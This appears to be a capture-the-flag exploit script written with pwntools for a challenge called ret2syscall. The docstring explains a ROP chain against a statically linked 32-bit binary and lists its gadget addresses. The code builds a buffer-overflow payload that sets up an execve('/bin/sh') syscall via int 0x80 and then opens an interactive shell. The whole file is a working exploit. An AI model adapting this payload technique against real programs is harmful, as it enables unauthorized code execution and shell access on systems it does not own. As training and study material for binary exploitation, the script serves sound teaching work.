#!/usr/bin/env python3
"""ret2syscall -- build a ``execve("/bin/sh", 0, 0)`` syscall out of ROP gadgets.

The target is statically linked, NX is on, there is no ``system`` but a
``/bin/sh`` string exists in ``.data``.  We therefore set up the syscall
registers by hand and jump to ``int 0x80``:

    eax = 0x0b          (__NR_execve)
    ebx = &"/bin/sh"
    ecx = 0
    edx = 0

Gadgets (found with ``tools/elfkit.py``):

    0x080bb196  pop eax; ret
    0x0806eb90  pop edx; pop ecx; pop ebx; ret
    0x08049421  int 0x80
    0x080be408  "/bin/sh"
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import flat, p32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2syscall"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)


def build_payload() -> bytes:
    return flat(
        b"A" * T["offset"],
        p32(T["pop_eax_ret"]), p32(T["execve_nr"]),
        p32(T["pop_edx_ecx_ebx_ret"]), p32(0), p32(0), p32(T["bin_sh"]),
        p32(T["int_0x80"]),
    )


def exploit(io) -> None:
    io.sendline(build_payload())
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    targets.assert_target(NAME, elf)
    payload = build_payload()
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, payload)
        return 0
    exploit(pwnkit.start(BIN, args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
